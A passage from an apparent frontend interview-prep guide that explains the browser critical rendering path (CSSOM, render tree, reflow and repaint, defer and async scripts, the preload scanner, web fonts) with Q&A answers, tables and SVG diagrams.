  <text fill="currentColor" font-size="12.5" font-weight="600" x="335" y="255.6" text-anchor="middle">Composite</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="335" y="270.6" text-anchor="middle">on the GPU</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="120,259 135,259"/>
  <path fill="currentColor" fill-opacity=".8" d="M143,259L135,263.5L135,254.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="255,259 270,259"/>
  <path fill="currentColor" fill-opacity=".8" d="M278,259L270,263.5L270,254.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="300" text-anchor="middle">No CSSOM, no render tree: CSS is render-blocking.</text>
</svg>
```

**Key terms**

- **Critical Rendering Path (CRP)** — the full sequence from bytes to pixels: DOM, CSSOM, render tree, layout, paint, composite.
- **DOM** — object tree from HTML (previous topic).
- **CSSOM** — object tree the browser builds from CSS; holds computed style rules. Render-blocking to construct.
- **Render tree** — DOM ∩ CSSOM: only the nodes that will be *rendered* (excludes `display:none` and non-visual nodes like `<head>`).
- **Layout / reflow** — computing the geometry (position + size) of every render-tree node. Triggered by DOM/style/size changes.
- **Paint** — filling in pixels: colors, text, borders, shadows — recorded as draw commands, grouped into layers.
- **Composite** — assembling painted layers (with transforms/opacity) into the final frame, done on the GPU.
- **Render-blocking** — CSS: the browser won't do first meaningful paint until render-blocking CSS is parsed.
- **Parser-blocking** — a synchronous `<script>` that halts DOM construction until it downloads and executes.
- **`defer`** — download in parallel, run after parsing, in order — non-blocking, DOM-ready.
- **`async`** — download in parallel, run ASAP, unordered — non-blocking, for independent scripts.
- **Preload scanner** — a secondary parser that scans ahead for resources to start downloads early, even while blocked.
- **Critical CSS** — the minimal CSS needed to style above-the-fold content, inlined to avoid a blocking round-trip.

**Why interviewers ask this**

The CRP is the single best test of whether you can reason about **loading performance** from first principles rather than cargo-culting "put scripts at the bottom." A junior recites "HTML, CSS, JS." A senior can say *why* CSS blocks rendering (no FOUC), *why* a `<script>` in `<head>` without `defer` delays first paint (parser-blocking + waits for prior CSS), and *what they'd measure* (FCP, LCP) and change (inline critical CSS, `defer` scripts, preconnect, reduce critical bytes). It's also the foundation for **Core Web Vitals** work — you can't improve **LCP** or eliminate render-blocking resources if you don't know the path. Interviewers love the follow-up "your first paint is 4 seconds, walk me through diagnosing it" because it forces you to map real tools (Lighthouse, the Performance panel, the network waterfall) onto this mental model. Get the CRP right and most loading-performance questions answer themselves.

**Common confusions**

- "JS is render-blocking" — more precisely, a *synchronous* `<script>` is **parser-blocking** (halts DOM construction). CSS is what's classically **render-blocking**. `defer`/`async` scripts are neither.
- "The browser paints as soon as it has the DOM" — no; it waits for the **CSSOM** too, because it needs computed styles to build the render tree.
- "Reflow and repaint are the same" — layout/reflow recomputes *geometry*; paint/repaint refills *pixels*. A color change repaints without reflow; a size change reflows *and* repaints.
- "`display:none` and `visibility:hidden` are equivalent" — `display:none` removes the node from the **render tree** (no layout, no paint, no space); `visibility:hidden` keeps it in the tree, laid out and occupying space, just not painted.
- "Putting scripts at the end of `<body>` is the same as `defer`" — nearly, but `defer` starts the download *earlier* (during parsing) and still runs before `DOMContentLoaded` in order; end-of-body scripts download late.
- "Async makes scripts run in order" — `async` is *unordered*; whichever downloads first runs first. Use `defer` when order matters.

**What follows from this topic**

The CRP is the backbone of the whole performance half of the primer. "What blocks first paint" flows into **Core Web Vitals** (FCP, LCP) and **loading performance** (resource hints, code splitting, critical CSS). "Layout → paint → composite" and "reflow vs repaint" flow into **runtime performance** (layout thrashing, GPU-composited animations, 60fps). The parser-blocking/`defer`/`async` material connects back to **HTML & the DOM** (how scripts pause parsing) and forward to **rendering strategies** (SSR gives HTML the browser can paint before JS arrives, sidestepping a CSR blank screen). Master the path once and you have the map for nearly every "make it faster" question.

### Q1. Walk me through the critical rendering path from response to pixels.

The pipeline, in order:

```
HTML bytes ──► DOM  ─┐
                     ├─► Render Tree ──► Layout ──► Paint ──► Composite ──► PIXELS
CSS bytes  ──► CSSOM ┘        (visible        (geometry)  (fill        (GPU
                              nodes only)                  pixels)      layers)
```

1. **HTML → DOM** — parser builds the object tree, incrementally, as bytes arrive.
2. **CSS → CSSOM** — CSS is fetched and parsed into a style tree. **Render-blocking**: the browser won't paint meaningfully until this is ready.
3. **Render tree** — DOM combined with CSSOM, keeping only *rendered* nodes (drops `<head>`, `display:none`).
4. **Layout (reflow)** — compute each node's exact position and size (geometry) given the viewport.
5. **Paint** — record draw commands (text, colors, borders) into paint layers.
6. **Composite** — the GPU assembles the layers, applying transforms/opacity, into the final frame.

The two things worth flagging as you narrate it: **CSS blocks the render tree** (so it blocks first paint), and a **synchronous script can block DOM construction**. Everything about loading performance is shortening this path to first paint. LCP/FCP measure the payoff (Core Web Vitals topic).

### Q2. What is the CSSOM and why must the browser build it before painting?

The **CSSOM (CSS Object Model)** is the tree the browser builds by parsing all CSS — inline, `<style>`, and external `<link>` stylesheets — resolving the cascade, inheritance, and specificity into a structure of computed style rules. It's the styling counterpart to the DOM.

The browser needs it before painting because **it can't build the render tree without computed styles.** To decide whether a node is even visible (`display:none` → excluded), what size and color it is, and how it stacks, the browser must have resolved styles. Painting the DOM without the CSSOM would mean either an unstyled flash (FOUC) or repainting once styles arrive — both worse than briefly waiting.

This is *why CSS is render-blocking*: CSSOM construction gates the render tree, and the render tree gates paint. The optimization that follows: **minimize and prioritize CSS on the critical path** — inline critical CSS, load non-critical CSS non-blocking (`media` queries, `preload`+swap), and keep the stylesheet small.

### Q3. Why is CSS render-blocking, and how do you reduce its cost without giving up styling?

**Why:** the browser needs a complete **CSSOM** to build the render tree, and it treats a **flash of unstyled content (FOUC)** as worse than a small delay — so it withholds first meaningful paint until render-blocking CSS is parsed. CSS is also *not* incremental the way HTML is: a later rule can override an earlier one (the cascade), so the browser generally needs the whole stylesheet before it can safely compute final styles.

**Reduce the cost (as a browser mechanism, not styling advice):**
- **Inline critical CSS** — put the minimal above-the-fold styles directly in `<head>` so first paint needs no extra round-trip; load the rest asynchronously.
- **Split by media** — `<link rel="stylesheet" href="print.css" media="print">` is *not* render-blocking for screen rendering.
- **Load non-critical CSS non-blocking** — `rel="preload" as="style"` then swap to `stylesheet`, or `media="print"` onload swap.
- **Reduce bytes** — remove unused CSS, minify, compress (br/gzip). Fewer critical bytes = faster CSSOM.

The goal: shrink the render-blocking CSS on the path to first paint; defer everything else.

### Q4. Distinguish parser-blocking from render-blocking. Which applies to CSS vs JS?

Two different blocks, often conflated:

- **Render-blocking (CSS)** — the resource must be processed before the browser will do **first meaningful paint**. CSS is the classic render-blocking resource: no CSSOM, no render tree, no paint.
- **Parser-blocking (synchronous JS)** — the resource halts **DOM construction** while it downloads and executes, because a script can mutate the DOM (`document.write`) or read it. A plain `<script src>` in the middle of the body stops the parser until it finishes.

```html
<link rel="stylesheet" href="app.css">  <!-- render-blocking: delays first paint -->
<script src="app.js"></script>          <!-- parser-blocking: halts DOM construction -->
<script defer src="app.js"></script>    <!-- neither: parses in parallel, runs after DOM -->
```

A subtlety worth stating: a synchronous script *also* waits for any **pending CSS above it** to finish (because it might read computed styles via `getComputedStyle`), so CSS in `<head>` can indirectly delay your scripts too. The cure for both: `defer`/`async` your JS and keep critical CSS lean.

### Q5. Compare `defer`, `async`, and default `<script>`. When do you use each?

```html
<script src="a.js"></script>              <!-- default: parser-blocking -->
<script async src="analytics.js"></script><!-- download parallel, run ASAP, unordered -->
<script defer src="app.js"></script>      <!-- download parallel, run after parse, in order -->
<script type="module" src="app.mjs"></script> <!-- deferred by default -->
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" role="img" aria-label="How each kind of script overlaps with HTML parsing: default stops it, async interrupts it, defer runs after it" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Default, async and defer</text>
  <text x="10" y="37" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">No attribute</text>
  <text x="388" y="37" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">parsing stops for both</text>
  <text x="10" y="59.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">HTML</text>
  <text x="10" y="84.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Script</text>
  <rect x="60" y="44" width="60" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="90.0" y="59.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <rect x="260" y="44" width="120" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="320.0" y="59.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <rect x="120" y="69" width="90" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="165.0" y="84.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <rect x="212" y="69" width="46" height="22" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="235.0" y="84.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run</text>
  <text x="10" y="119" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">async</text>
  <text x="388" y="119" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">runs as soon as it arrives</text>
  <text x="10" y="141.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">HTML</text>
  <text x="10" y="166.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Script</text>
  <rect x="60" y="126" width="150" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="135.0" y="141.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <rect x="260" y="126" width="70" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="295.0" y="141.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <rect x="120" y="151" width="90" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="165.0" y="166.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <rect x="212" y="151" width="46" height="22" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="235.0" y="166.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run</text>
  <text x="10" y="201" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">defer</text>
  <text x="388" y="201" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">runs after parsing, in order</text>
  <text x="10" y="223.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">HTML</text>
  <text x="10" y="248.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Script</text>
  <rect x="60" y="208" width="180" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="150.0" y="223.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <rect x="120" y="233" width="90" height="22" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="165.0" y="248.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <rect x="244" y="233" width="46" height="22" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="267.0" y="248.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run</text>
  <text x="200" y="292" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Not to scale. Deferred scripts run before DOMContentLoaded.</text>
</svg>
```

| Attribute | Blocks parser? | Download | Execution timing | Order preserved? |
|---|---|---|---|---|
| (none) | **Yes** | when reached | immediately, blocks parse | in document order |
| `async` | No | parallel | as soon as downloaded | **No** (race) |
| `defer` | No | parallel | after DOM parsed, before `DOMContentLoaded` | **Yes** |
| `type="module"` | No | parallel | deferred (like defer) | Yes |

When to use:
- **`defer`** — your app/framework scripts that need the DOM and depend on order. The sensible default.
- **`async`** — independent, order-agnostic scripts: analytics, ads, third-party widgets.
- **Default (no attr)** — rarely; only tiny inline config that must run before subsequent parsing, or when a later inline script depends on it synchronously.

The senior line: "`defer` everything app-related; `async` the independent third-party stuff; never leave a heavy render-blocking script in `<head>`."

### Q6. What is the render tree and how does it differ from the DOM?

The **render tree** is the combination of the DOM and the CSSOM, containing **only the nodes that will actually be rendered**, each annotated with its computed styles. It's what layout and paint operate on.

Differences from the DOM:
- **Non-visual nodes are excluded** — `<head>`, `<meta>`, `<script>`, `<title>` aren't in the render tree.
- **`display:none` nodes are excluded** — they produce no box, so they're absent (no geometry, no paint, no space).
- **Pseudo-elements are included** — `::before`/`::after` with content exist in the render tree but not the DOM.
- **Each node carries computed style** — the render tree knows color/size/visibility; the DOM alone doesn't.

Key contrast for interviews: **`display:none`** removes a node from the render tree entirely, while **`visibility:hidden`** keeps it (it's laid out and occupies space, just not painted). That's why toggling `display` triggers layout, but toggling `visibility` only repaints.

### Q7. Reflow vs repaint vs composite — define each and give a trigger for each.

Three stages of the back half of the pipeline, in increasing cheapness:

| Stage | What it does | Example trigger | Cost |
|---|---|---|---|
| **Reflow (layout)** | Recompute geometry (position/size) of nodes | Changing `width`, `height`, `top`, font-size, adding DOM nodes, reading `offsetHeight` | Most expensive — can cascade to the whole subtree |
| **Repaint** | Refill pixels without changing geometry | Changing `color`, `background`, `box-shadow`, `visibility` | Medium — repaints affected layers |
| **Composite** | Reassemble existing painted layers on the GPU | Changing `transform`, `opacity` (on a promoted layer) | Cheapest — no layout, no paint, GPU-only |

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 238" role="img" aria-label="Changing width runs layout, paint and composite, changing color runs paint and composite, changing transform runs composite only" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Where a style change enters the pipeline</text>
  <text x="14" y="50" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">width, top</text>
  <text x="14" y="66" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">reflow</text>
  <rect x="112" y="36" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="154.0" y="57.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Layout</text>
  <rect x="208" y="36" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="250.0" y="57.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Paint</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="196.0,53.0 201.0,53.0"/>
  <path d="M208.0,53.0L201.0,57.0L201.0,49.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="304" y="36" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="346.0" y="57.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Composite</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="292.0,53.0 297.0,53.0"/>
  <path d="M304.0,53.0L297.0,57.0L297.0,49.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="14" y="104" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">color</text>
  <text x="14" y="120" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">repaint</text>
  <rect x="112" y="90" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="154.0" y="111.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="208" y="90" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="250.0" y="111.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Paint</text>
  <rect x="304" y="90" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="346.0" y="111.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Composite</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="292.0,107.0 297.0,107.0"/>
  <path d="M304.0,107.0L297.0,111.0L297.0,103.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="14" y="158" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">transform,</text>
  <text x="14" y="174" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">opacity</text>
  <rect x="112" y="144" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="154.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="208" y="144" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="250.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="304" y="144" width="84" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="346.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Composite</text>
  <text x="200" y="213" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Each stage forces the ones after it. Composite-only is</text>
  <text x="200" y="230" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">nearly free, if the element is on its own layer.</text>
</svg>
```

The performance rule this yields: **animate `transform` and `opacity`, not `width`/`top`/`left`.** Transform/opacity changes can be handled by the compositor thread + GPU, skipping main-thread layout and paint entirely — which is why they hit 60fps under load, while animating layout properties janks. A reflow always forces a subsequent repaint and composite; a repaint forces a composite; a composite-only change is nearly free. This is the bridge into runtime performance.

### Q8. Your First Contentful Paint is 4 seconds. Walk me through diagnosing it.

Systematic approach, mapping tools onto the CRP:

1. **Open the network waterfall / Lighthouse.** Look for **render-blocking resources** flagged — usually blocking CSS and synchronous scripts in `<head>`.
2. **Check TTFB** — if the server took 2s to send the first byte, no front-end CRP fix helps; that's a backend/CDN/cache problem (cross-ref Networking).
3. **Count critical resources and bytes** — how many render-blocking CSS/JS files sit between the HTML and first paint? How big?
4. **Check for parser-blocking scripts** — a synchronous `<script>` in `<head>` delays DOM construction *and* waits for prior CSS.
5. **Look at the Performance panel** — where does the first paint marker fall, and what's on the main thread before it (long parse? big CSSOM? script execution)?

Fixes in priority order: fix TTFB (caching/CDN); **inline critical CSS** and defer the rest; **`defer`/`async` scripts**; **preconnect/preload** critical origins and fonts; reduce/compress critical bytes; remove unused CSS. Always **measure before and after** (Lighthouse lab + field/RUM). The framing interviewers want: "find what's on the critical path to first paint, then shrink or defer it."

### Q9. What is the preload scanner and why does it matter?

While the main parser is **blocked** (e.g. on a synchronous script), the browser runs a secondary, lightweight **preload scanner** that skims ahead through the raw HTML looking for resources — `<img>`, `<link>`, `<script src>` — and **starts downloading them early**, in parallel, before the parser formally reaches them. It's a pure performance optimization: it keeps the network busy during parser stalls.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="While a script blocks the parser, an image named in the HTML starts downloading, but one added by JavaScript starts late" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The preload scanner works during a stall</text>
  <text x="10" y="51.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Parser</text>
  <rect x="96" y="34" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="116.0" y="51.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <rect x="138" y="34" width="130" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="203.0" y="51.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">blocked by app.js</text>
  <rect x="270" y="34" width="118" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="329.0" y="51.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <text x="10" y="91.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">app.js</text>
  <rect x="138" y="74" width="88" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="182.0" y="91.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <rect x="228" y="74" width="40" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="248.0" y="91.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run</text>
  <text x="10" y="131.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Image in HTML</text>
  <rect x="146" y="114" width="100" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="196.0" y="131.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <text x="10" y="171.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Image from JS</text>
  <rect x="268" y="154" width="100" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="318.0" y="171.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <text x="262" y="171" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">invisible until JS runs</text>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The scanner skims the raw HTML ahead of the parser.</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Keep the LCP image in the HTML, or preload it.</text>
</svg>
```

Why it matters to you:
- It's *why* even a parser-blocking script doesn't fully serialize all downloads — subsequent resources still get discovered and fetched.
- It only sees resources in the **static HTML**. Resources injected by JavaScript (e.g. `new Image().src = ...`, dynamically added `<link>`) are **invisible** to it and download late — a reason to keep critical resources in the initial HTML or use explicit **`<link rel="preload">`** hints so the scanner finds them.

Practical takeaway: put critical resource references in the initial HTML (or preload them) so the scanner can start them ASAP; don't hide your LCP image behind JS.

### Q10. Where do web fonts fit in the critical path, and how do you stop them causing layout shift or invisible text?

Fonts are a subtle CRP hazard because text can't paint (or paints wrong) until the font is available, and swapping fonts can shift layout:

- **FOIT (Flash of Invisible Text)** — the browser hides text while the font downloads; a slow font = blank text hurting FCP/LCP.
- **FOUT (Flash of Unstyled Text)** — text shows in a fallback font, then swaps to the web font, causing a reflow / **CLS** if metrics differ.

Controls:
- **`font-display: swap`** — show fallback immediately, swap when ready (favor FCP; risk of shift). `optional` avoids the swap-shift entirely on slow connections.
- **`<link rel="preload" as="font" crossorigin>`** — start the font download early so it's ready near first paint.
- **`size-adjust` / fallback font metrics** (`ascent-override`, etc.) — match the fallback's metrics to the web font so the swap doesn't shift layout (kills font-related CLS).
- **Self-host + subset** — avoid a third-party connection round-trip and ship only needed glyphs.

This is a favorite because it touches CRP (render-blocking-ish behavior), LCP (text paint), and CLS (layout shift) at once.

### Q11. Does CSS block JavaScript execution? Explain the interaction.

Yes, indirectly. A **synchronous `<script>` waits for any pending CSS *above it* to finish loading and parsing** before it executes. The reason: a script might call `getComputedStyle(el)` or read layout, and the browser can't return correct style/geometry until the CSSOM is complete. So the browser blocks script execution behind CSSOM construction to guarantee the script sees accurate styles.

```html
<link rel="stylesheet" href="slow.css">  <!-- takes 2s -->
<script>
  // This does NOT run until slow.css is downloaded and the CSSOM is built,
  // even though the script itself is tiny — it might read computed styles.
  console.log(getComputedStyle(document.body).color);
</script>
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 226" role="img" aria-label="An inline script waits for the stylesheet above it to load and for the CSSOM before it runs" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A slow stylesheet delays the script below it</text>
  <text x="10" y="53.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">slow.css</text>
  <rect x="80" y="36" width="156" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="158.0" y="53.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download: 2s</text>
  <rect x="238" y="36" width="60" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="268.0" y="53.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">CSSOM</text>
  <text x="10" y="101.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Script</text>
  <rect x="100" y="84" width="198" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="199.0" y="101.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">waits, though it is tiny</text>
  <rect x="300" y="84" width="40" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="320.0" y="101.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run</text>
  <text x="10" y="149.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Parser</text>
  <rect x="60" y="132" width="38" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="100" y="132" width="240" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="220.0" y="149.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">stopped at the script</text>
  <rect x="342" y="132" width="48" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="366.0" y="149.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="299.0,62.0 299.0,84.0"/>
  <text x="200" y="201" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The script might read computed styles, so the browser</text>
  <text x="200" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">makes sure they are right before it runs.</text>
</svg>
```

Consequences: a slow stylesheet in `<head>` can delay your inline scripts, not just first paint. This is another argument for lean critical CSS and for `defer`ring scripts (a deferred script runs after parsing anyway, so it's less entangled). It's a classic "gotcha" question that separates people who've actually profiled loading from those who've only read that "CSS is render-blocking."

### Q12. How do `display:none`, `visibility:hidden`, and `opacity:0` differ in the rendering pipeline?

All three hide an element, but they hit different pipeline stages — which is exactly why they perform differently:

| Property | In render tree? | Takes up space (layout)? | Painted? | Cost to toggle |
|---|---|---|---|---|
| `display:none` | **No** | No | No | Reflow (node enters/leaves layout) |
| `visibility:hidden` | Yes | **Yes** | No | Repaint only (geometry unchanged) |
| `opacity:0` | Yes | Yes | Yes (fully transparent) | Composite only (if on its own layer) |

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="display none closes the gap, visibility hidden leaves an empty space, opacity zero leaves a painted but transparent box" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Three ways to hide the middle box</text>
  <text x="14" y="41" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">display: none</text>
  <rect x="14" y="48" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="34.0" y="66.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="58" y="48" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="78.0" y="66.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <text x="160" y="58" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">no box, no space</text>
